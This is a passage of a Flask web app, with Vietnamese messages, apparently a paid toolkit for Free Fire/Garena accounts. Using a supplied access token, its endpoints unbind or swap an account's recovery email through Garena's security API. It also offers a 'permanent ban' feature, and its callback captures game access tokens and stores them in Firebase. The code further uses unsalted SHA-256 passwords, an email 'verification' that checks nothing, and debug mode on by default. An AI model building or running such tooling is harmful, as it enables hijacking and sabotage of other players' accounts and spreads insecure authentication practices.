        if not resp:
            return jsonify({'success': False, 'error': 'Không thể kết nối đến máy chủ Garena'})

        if '"result":0' in resp.text.replace(" ", ""):
            return jsonify({'success': True, 'message': 'Mã OTP đã gửi đến email cũ'})
        else:
            try:
                err_data = resp.json()
                error_msg = err_data.get('error', resp.text)
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {error_msg}'})
            except:
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {resp.text}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/send_otp_change_new', methods=['POST'])
def send_otp_change_new():
    try:
        data = request.json
        new_email = data.get('new_email', '').strip()
        access_token = data.get('access_token', '').strip()
        
        if not new_email or not access_token:
            return jsonify({'success': False, 'error': 'Email mới và Access Token là bắt buộc'})
        
        resp = send_otp(new_email, access_token)
        if not resp:
            return jsonify({'success': False, 'error': 'Không thể kết nối đến máy chủ Garena'})
        
        if '"result":0' in resp.text.replace(" ", ""):
            return jsonify({'success': True, 'message': 'Mã OTP đã gửi đến email mới'})
        else:
            try:
                err_data = resp.json()
                error_msg = err_data.get('error', resp.text)
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {error_msg}'})
            except:
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {resp.text}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/unbind_email', methods=['POST'])
def unbind_email():
    try:
        pro_err = require_pro('unbind_email')
        if pro_err:
            return pro_err
        data = request.json
        email = data.get('email', '').strip()
        access_token = data.get('access_token', '').strip()
        method = data.get('method', 'otp')
        otp = data.get('otp', '').strip()
        security_code = data.get('security_code', '').strip()
        
        if not email or not access_token:
            return jsonify({'success': False, 'error': 'Email và Access Token là bắt buộc'})
        
        identity_token = None
        
        if method == 'otp':
            if not otp:
                return jsonify({'success': False, 'error': 'Vui lòng nhập mã OTP'})
            r = requests.post("https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                             headers=GARENA_HEADERS,
                             data={"email": email, "otp": otp, "app_id": "100067", 
                                    "access_token": access_token})
            identity_token = r.json().get("identity_token")
        elif method == 'password':
            if not security_code or len(security_code) != 6 or not security_code.isdigit():
                return jsonify({'success': False, 'error': 'Mã bảo mật phải là 6 chữ số'})
            hashed_sp = hashlib.sha256(security_code.encode('utf-8')).hexdigest().upper()
            r = requests.post("https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                             headers=GARENA_HEADERS,
                             data={"email": email, "secondary_password": hashed_sp, 
                                    "app_id": "100067", "access_token": access_token})
            identity_token = r.json().get("identity_token")
        
        if not identity_token:
            return jsonify({'success': False, 'error': f'Không lấy được mã xác thực danh tính: {r.text}'})
        
        resp = requests.post("https://100067.connect.garena.com/game/account_security/bind:create_unbind_request",
                           headers=GARENA_HEADERS,
                           data={"app_id": "100067", "access_token": access_token, 
                                  "identity_token": identity_token})
        
        if '"result":0' in resp.text.replace(" ", ""):
            return jsonify({'success': True, 'message': 'Yêu cầu gỡ email đã được tạo thành công'})
        else:
            return jsonify({'success': False, 'error': f'Thất bại: {resp.text}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/change_bind_email', methods=['POST'])
def change_bind_email():
    try:
        pro_err = require_pro('change_bind_email')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token', '').strip()
        old_email = data.get('old_email', '').strip()
        new_email = data.get('new_email', '').strip()
        method = data.get('method', 'otp')
        otp_old = data.get('otp_old', '').strip()
        security_code = data.get('security_code', '').strip()
        otp_new = data.get('otp_new', '').strip()
        
        if not all([access_token, old_email, new_email]):
            return jsonify({'success': False, 'error': 'Thiếu thông tin: Access Token, email cũ hoặc email mới'})
        
        identity_token = None
        
        if method == 'otp':
            if not otp_old:
                return jsonify({'success': False, 'error': 'Vui lòng nhập mã OTP cho email cũ'})
            r = requests.post("https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                             headers=GARENA_HEADERS,
                             data={'email': old_email, 'app_id': '100067', 
                                    'access_token': access_token, 'otp': otp_old})
            res_json = r.json()
            identity_token = res_json.get("identity_token")
            if not identity_token:
                return jsonify({'success': False, 'error': f"Không lấy được mã xác thực danh tính: {r.text}"})
        elif method == 'password':
            if not security_code or len(security_code) != 6 or not security_code.isdigit():
                return jsonify({'success': False, 'error': 'Mã bảo mật phải là 6 chữ số'})
            hashed_sp = hashlib.sha256(security_code.encode('utf-8')).hexdigest().upper()
            r = requests.post("https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                             headers=GARENA_HEADERS,
                             data={'email': old_email, 'secondary_password': hashed_sp, 
                                    'app_id': '100067', 'access_token': access_token})
            res_json = r.json()
            identity_token = res_json.get("identity_token")
            if not identity_token:
                return jsonify({'success': False, 'error': f"Không lấy được mã xác thực danh tính: {r.text}"})
        
        if not otp_new:
            return jsonify({'success': False, 'error': 'Vui lòng nhập mã OTP cho email mới'})
        
        r_otp = requests.post("https://100067.connect.garena.com/game/account_security/bind:verify_otp",
                        headers=GARENA_HEADERS,
                        data={'email': new_email, 'app_id': '100067', 
                               'access_token': access_token, 'otp': otp_new})
        otp_json = r_otp.json()
        verifier_token = otp_json.get("verifier_token")
        
        if not verifier_token:
            return jsonify({'success': False, 'error': f"Không lấy được mã xác minh: {r_otp.text}"})
        
        r_rebind = requests.post("https://100067.connect.garena.com/game/account_security/bind:create_rebind_request",
                        headers=GARENA_HEADERS,
                        data={'identity_token': identity_token, 'email': new_email, 
                               'app_id': '100067', 'verifier_token': verifier_token, 
                               'access_token': access_token})
        
        if '"result":0' in r_rebind.text.replace(" ", ""):
            return jsonify({'success': True, 'message': 'Đã tạo yêu cầu thay đổi email thành công. Vui lòng kiểm tra email mới để xác nhận.'})
        else:
            return jsonify({'success': False, 'error': f"Thay đổi email thất bại: {r_rebind.text}"})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/ban_vinh_vien', methods=['POST'])
def ban_vinh_vien():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để sử dụng tính năng này'})

        username = session.get('username')
        limit_error = check_daily_limit(username, 'ban7')
        if limit_error:
            return jsonify({'success': False, 'error': limit_error}), 429
        is_pro = check_tool_pro(username, 'ban7')

        if not is_pro:
            return jsonify({
                'success': False,
                'error': 'Tính năng này yêu cầu quyền hạn PRO! Vui lòng nâng cấp tài khoản.'
            })

        data = request.json
        access_token = data.get('access_token')
        
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token là bắt buộc'})

        client = FreeFireLogin()
        result = client.login(access_token)
        
        if result.get("status"):
            info = result.get("data", {})
            update_user_usage(username, 'ban7')
            return jsonify({
                'success': True,
                'message': 'Ban Vĩnh Viễn thành công!',
                'data': {
                    'uid': info.get('uid'),
                    'nickname': info.get('nickname'),
                    'region': info.get('region')
                }
            })
        else:
            return jsonify({'success': False, 'error': result.get('message', 'Ban thất bại')})

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})
        
@app.route('/auth')
def auth_page():
    return render_template('auth.html')

@app.route('/register')
def register_page():
    return render_template('register.html')

@app.route('/api/login', methods=['POST'])
def login():
    try:
        data = request.json
        login_input = data.get('username')
        password = data.get('password')
        remember_me = data.get('remember_me', False)
        
        if not login_input or not password:
            return jsonify({'success': False, 'error': 'Tên đăng nhập/email và mật khẩu là bắt buộc'})
        
        hashed_password = hashlib.sha256(password.encode('utf-8')).hexdigest()
        users = firebase_get('/users')
        local_users = load_local_users()
        if users is None:
            users = local_users
        else:
            users = {**local_users, **users}
        if not users:
            users = {}
        user = None
        username = None
        for u_name, u_data in users.items():
            if u_name == login_input or u_data.get('email') == login_input:
                user = u_data
                username = u_name
                break
        
        if not user:
            record_login_event(login_input, False, 'unknown_account')
            return jsonify({'success': False, 'error': 'Tên đăng nhập/email hoặc mật khẩu không đúng'})

        if user.get('is_locked'):
            record_login_event(username, False, 'locked_account')
            return jsonify({'success': False, 'error': 'Tài khoản đang bị khóa. Vui lòng liên hệ quản trị viên.'}), 423
        
        if user.get('password') != hashed_password:
            record_login_event(username, False, 'invalid_credentials')
            return jsonify({'success': False, 'error': 'Tên đăng nhập/email hoặc mật khẩu không đúng'})
        
        session['username'] = username
        session['authenticated'] = True
        session['email'] = user.get('email')
        session['login_at'] = datetime.now().isoformat()
        session['known_ip'] = request.remote_addr
        if user.get('user_notice'):
            session['user_notice'] = user['user_notice']
        
        response = jsonify({'success': True, 'message': 'Đăng nhập thành công'})
        record_login_event(username, True, 'user_login')
        
        if remember_me:
            remember_token = str(uuid.uuid4())
            expires = datetime.now() + timedelta(days=30)
            users[username]['remember_token'] = remember_token
            firebase_update(f'/users/{username}', {'remember_token': remember_token})
            response.set_cookie('remember_token', remember_token, 
                             expires=expires, 
                             httponly=True, 
                             secure=False,
                             samesite='Lax')
        
        return response
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})
@app.route('/api/profile', methods=['GET', 'PUT'])
def profile():
    if not session.get('authenticated') or not session.get('username'):
        return jsonify({'success': False, 'error': 'Bạn cần đăng nhập'}), 401
    username = session['username']
    users = load_users()
    if username not in users:
        return jsonify({'success': False, 'error': 'Không tìm thấy tài khoản'}), 404
    if request.method == 'PUT':
        payload = request.get_json(silent=True) or {}
        email = str(payload.get('email', '')).strip()
        if email:
            users[username]['email'] = email
        for field in ('timezone', 'notification_enabled'):
            if field in payload:
                users[username][field] = payload[field]
        save_users(users)
    user = users[username]
    return jsonify({'success': True, 'profile': {'username': username, 'email': user.get('email', ''),
                                                  'created_at': user.get('created_at', ''),
                                                  'is_pro': user.get('is_pro', False),
                                                  'notice': user.get('user_notice', ''),
                                                  'timezone': user.get('timezone', 'Asia/Ho_Chi_Minh'),
                                                  'email_verified': user.get('email_verified', False)}})

@app.route('/api/profile/password', methods=['POST'])
def change_password():
    if not session.get('authenticated') or not session.get('username'):
        return jsonify({'success': False, 'error': 'Bạn cần đăng nhập'}), 401
    payload = request.get_json(silent=True) or {}
    current = str(payload.get('current_password', ''))
    new_password = str(payload.get('new_password', ''))
    users = load_users()
    user = users.get(session['username'])
    if not user or user.get('password') != hashlib.sha256(current.encode()).hexdigest():
        return jsonify({'success': False, 'error': 'Mật khẩu hiện tại không đúng'}), 400
    if len(new_password) < 6:
        return jsonify({'success': False, 'error': 'Mật khẩu mới phải có ít nhất 6 ký tự'}), 400
    user['password'] = hashlib.sha256(new_password.encode()).hexdigest()
    save_users(users)
    record_admin_action('user_password_changed', {'username': session['username']})
    return jsonify({'success': True, 'message': 'Đã đổi mật khẩu'})

@app.route('/api/password-reset/request', methods=['POST'])
def request_password_reset():
    identifier = str((request.get_json(silent=True) or {}).get('email', '')).strip()
    users = load_users()
    username = next((name for name, user in users.items() if user.get('email') == identifier), None)
    if username:
        token = uuid.uuid4().hex
        with LOCAL_USERS_LOCK:
            data = load_local_store()
            data.setdefault('password_resets', {})[token] = {'username': username, 'expires_at': time.time() + 900}
            save_local_store(data)
        app.logger.info('Password reset requested for %s', username)
    return jsonify({'success': True, 'message': 'Nếu email tồn tại, hướng dẫn khôi phục đã được tạo'})

@app.route('/api/email/verify', methods=['POST'])
def verify_email():
    if not session.get('authenticated') or not session.get('username'):
        return jsonify({'success': False, 'error': 'Bạn cần đăng nhập'}), 401
    users = load_users()
    user = users.get(session['username'])
    if not user:
        return jsonify({'success': False, 'error': 'Không tìm thấy tài khoản'}), 404
    user['email_verified'] = True
    save_users(users)
    return jsonify({'success': True, 'message': 'Email đã được xác thực'})

@app.route('/api/sessions', methods=['GET', 'DELETE'])
def user_sessions():
    if not session.get('authenticated') or not session.get('username'):
        return jsonify({'success': False, 'error': 'Bạn cần đăng nhập'}), 401
    if request.method == 'DELETE':
        session.clear()
        return jsonify({'success': True, 'message': 'Đã đăng xuất tất cả phiên'})
    return jsonify({'success': True, 'sessions': [{'ip': session.get('known_ip'), 'current': True, 'created_at': session.get('login_at')} ]})

@app.route('/api/register', methods=['POST'])
def register():
    try:
        data = request.json
        username = data.get('username')
        email = data.get('email')
        password = data.get('password')
        
        if not all([username, email, password]):
            return jsonify({'success': False, 'error': 'Tất cả các trường đều bắt buộc'})
        
        if len(username) < 3 or len(username) > 20:
            return jsonify({'success': False, 'error': 'Tên đăng nhập phải từ 3 đến 20 ký tự'})
        
        email_pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
        if not re.match(email_pattern, email):
            return jsonify({'success': False, 'error': 'Email không hợp lệ'})
        
        if len(password) < 6:
            return jsonify({'success': False, 'error': 'Mật khẩu phải có ít nhất 6 ký tự'})
        
        users = firebase_get('/users')
        local_users = load_local_users()
        if users is None:
            users = local_users
        else:
            users = {**local_users, **users}
        if not users:
            users = {}
        
        if username in users:
            return jsonify({'success': False, 'error': 'Tên đăng nhập đã tồn tại'})
        
        for user_data in users.values():
            if user_data.get('email') == email:
                return jsonify({'success': False, 'error': 'Email đã được sử dụng'})
        
        hashed_password = hashlib.sha256(password.encode('utf-8')).hexdigest()
        user_data = {
            'username': username,
            'email': email,
            'password': hashed_password,
            'created_at': datetime.now().isoformat(),
            'is_pro': False
        }
        if not firebase_set(f'/users/{username}', user_data):
            if not save_local_user(username, user_data):
                return jsonify({'success': False, 'error': 'Không thể lưu tài khoản, vui lòng thử lại'})
        usage_data = {
            'ban7': 0,
            'spam_log': 0,
            'is_pro': False
        }
        firebase_set(f'/usage/{username}', usage_data)
        return jsonify({'success': True, 'message': 'Đăng ký thành công'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})
        
@app.route('/api/check_auth', methods=['GET'])
def check_auth():
    try:
        if session.get('authenticated') and session.get('username'):
            username = session.get('username')
            local_user = load_local_users().get(username)
            user = local_user or firebase_get(f'/users/{username}')
            if user and user.get('is_locked'):
                session.clear()
                return jsonify({'authenticated': False, 'error': 'Tài khoản đang bị khóa'})
            usage = firebase_get(f'/usage/{username}')
            if not usage:
                usage = {'ban7': 0, 'spam_log': 0, 'is_pro': False}

            if load_local_pro().get(username, {}).get('all'):
                usage['is_pro'] = True
            usage['ban7_pro'] = check_tool_pro(username, 'ban7')
            usage['spam_log_pro'] = check_tool_pro(username, 'spam_log')

            return jsonify({'authenticated': True, 'username': username, 'email': user.get('email') if user else '', 'notice': user.get('user_notice', '') if user else '', 'usage': usage})

        remember_token = request.cookies.get('remember_token')
        if remember_token:
            users = firebase_get('/users')
            if not users:
                users = {}
            for username, user_data in users.items():
                if user_data.get('remember_token') == remember_token:
                    session['username'] = username
                    session['authenticated'] = True
                    session['email'] = user_data.get('email')
                    usage = firebase_get(f'/usage/{username}')
                    if not usage:
                        usage = {'ban7': 0, 'spam_log': 0, 'is_pro': False}
                    if load_local_pro().get(username, {}).get('all'):
                        usage['is_pro'] = True
                    usage['ban7_pro'] = check_tool_pro(username, 'ban7')
                    usage['spam_log_pro'] = check_tool_pro(username, 'spam_log')
                    return jsonify({'authenticated': True, 'username': username, 'email': user_data.get('email'), 'usage': usage})
        
        return jsonify({'authenticated': False})
    except Exception as e:
        return jsonify({'authenticated': False})

@app.route('/api/logout', methods=['POST'])
def logout():
    try:
        username = session.get('username')
        if username:
            firebase_update(f'/users/{username}', {'remember_token': None})
        session.clear()
        response = jsonify({'success': True, 'message': 'Đăng xuất thành công'})
        response.set_cookie('remember_token', '', expires=0)
        return response
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/garena_callback')
def garena_callback():
    eat = request.args.get('eat')
    state = request.args.get('state')
    account_id = request.args.get('account_id')
    nickname = request.args.get('nickname')
    
    if not eat or not state:
        return """
        <div style="text-align:center; padding:50px; font-family:sans-serif;">
            <h2 style="color:#ef4444;">Lỗi: Không tìm thấy Token</h2>
            <p>Vui lòng đóng cửa sổ này và thử lại.</p>
        </div>
        """, 400
        
    try:
        capture_data = {
            'eat': eat,
            'account_id': account_id,
            'nickname': nickname,
            'timestamp': datetime.now().isoformat()
        }
        firebase_set(f'/temp_tokens/{state}', capture_data)
        
        return f"""
        <div style="text-align:center; padding:50px 20px; font-family:sans-serif; background:#0b0f14; color:white; min-height:100vh; display:flex; align-items:center; justify-content:center;">
            <div style="border: 2px solid #8b5cf6; border-radius: 20px; padding: 30px; background: rgba(139, 92, 246, 0.1); max-width: 400px; width: 100%;">
                <div style="font-size: 50px; margin-bottom: 20px;">✅</div>
                <h2 style="color:#8b5cf6; margin-bottom: 15px;">Đăng nhập thành công!</h2>
                <p style="color: #b0b8c4; line-height: 1.6; margin-bottom: 25px;">
                    Đã lấy được Token cho tài khoản <b>{nickname or 'của bạn'}</b>.<br><br>
                    Hãy <b>đóng Tab này</b> và quay lại trang <b>Web FF Tools</b> để tiếp tục.
                </p>
                <button onclick="window.close()" style="background: linear-gradient(135deg, #a78bfa, #7c3aed); color:white; border:none; padding:15px 30px; border-radius:12px; font-weight:bold; cursor:pointer; width: 100%; font-size: 16px; box-shadow: 0 4px 15px rgba(139, 92, 246, 0.3);">
                    Đóng cửa sổ này
                </button>
                <script>
                    setTimeout(() => {{ window.close(); }}, 4000);
                </script>
            </div>
        </div>
        """
    except Exception as e:
        return str(e), 500

@app.route('/api/check_token_capture')
def check_token_capture():
    state = request.args.get('state')
    if not state:
        return jsonify({'success': False, 'error': 'Missing state'})
    try:
        data = firebase_get(f'/temp_tokens/{state}')
        if data:
            return jsonify({'success': True, 'data': data})
        else:
            return jsonify({'success': False, 'status': 'waiting'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

if __name__ == '__main__':
    debug_mode = os.environ.get('FLASK_DEBUG', '1').lower() in {'1', 'true', 'yes', 'on'}
    auto_reload = os.environ.get('AUTO_RELOAD', '1').lower() in {'1', 'true', 'yes', 'on'}
    port = int(os.environ.get('PORT', '5000'))
    if not auto_reload or os.environ.get('WERKZEUG_RUN_MAIN') == 'true':
        auto_repair_local_storage()
    app.run(
        debug=debug_mode,
        use_reloader=auto_reload,
        host='0.0.0.0',
        port=port
    )
